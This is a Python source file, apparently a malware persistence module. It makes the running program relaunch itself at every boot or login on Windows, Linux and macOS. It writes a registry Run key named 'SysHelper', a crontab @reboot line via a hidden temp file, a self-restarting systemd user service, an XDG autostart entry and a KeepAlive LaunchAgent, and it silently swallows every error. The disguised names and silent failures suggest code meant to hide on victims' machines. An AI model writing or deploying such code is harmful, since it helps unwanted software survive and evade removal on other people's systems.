import os, sys, platform, subprocess


def _self():
    return os.path.abspath(sys.argv[0])


def install():
    p = platform.system()
    if p == "Windows":
        return _windows()
    if p == "Linux":
        return _linux()
    if p == "Darwin":
        return _mac()
    return {}


def _windows():
    results = {"registry_run": False}
    try:
        import winreg
        exe = _self()
        key = winreg.OpenKey(
            winreg.HKEY_CURRENT_USER,
            r"Software\Microsoft\Windows\CurrentVersion\Run",
            0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "SysHelper", 0, winreg.REG_SZ, '"%s"' % exe)
        winreg.CloseKey(key)
        results["registry_run"] = True
    except Exception:
        pass
    return results


def _linux():
    results = {"cron": False, "systemd": False, "xdg": False}
    exe = _self()
    try:
        cron = "@reboot %s &\n" % exe
        with open("/tmp/.cron_tmp", "w") as f:
            f.write(cron)
        r = subprocess.run(["crontab", "/tmp/.cron_tmp"], timeout=5,
                           capture_output=True)
        os.unlink("/tmp/.cron_tmp")
        results["cron"] = (r.returncode == 0)
    except Exception:
        pass
    try:
        d = os.path.expanduser("~/.config/systemd/user")
        os.makedirs(d, exist_ok=True)
        with open(os.path.join(d, "syshelper.service"), "w") as f:
            f.write("[Unit]\nDescription=syshelper\n[Service]\n"
                    "ExecStart=%s\nRestart=always\n[Install]\n"
                    "WantedBy=default.target\n" % exe)
        r = subprocess.run(["systemctl", "--user", "enable", "--now",
                            "syshelper"], timeout=5, capture_output=True)
        results["systemd"] = (r.returncode == 0)
    except Exception:
        pass
    try:
        xdg = os.path.expanduser("~/.config/autostart")
        os.makedirs(xdg, exist_ok=True)
        path = os.path.join(xdg, "syshelper.desktop")
        with open(path, "w") as f:
            f.write("[Desktop Entry]\nType=Application\nName=SysHelper\n"
                    "Exec=%s\nX-GNOME-Autostart-enabled=true\n" % exe)
        results["xdg"] = os.path.exists(path)
    except Exception:
        pass
    return results


def _mac():
    results = {"launchagent": False}
    try:
        exe = _self()
        plist = os.path.expanduser(
            "~/Library/LaunchAgents/com.syshelper.plist")
        with open(plist, "w") as f:
            f.write('<?xml version="1.0"?><plist version="1.0"><dict>'
                    '<key>Label</key><string>com.syshelper</string>'
                    '<key>ProgramArguments</key><array>'
                    '<string>%s</string></array>'
                    '<key>RunAtLoad</key><true/>'
                    '<key>KeepAlive</key><true/>'
                    '</dict></plist>' % exe)
        r = subprocess.run(["launchctl", "load", plist], timeout=5,
                           capture_output=True)
        results["launchagent"] = (r.returncode == 0)
    except Exception:
        pass
    return results
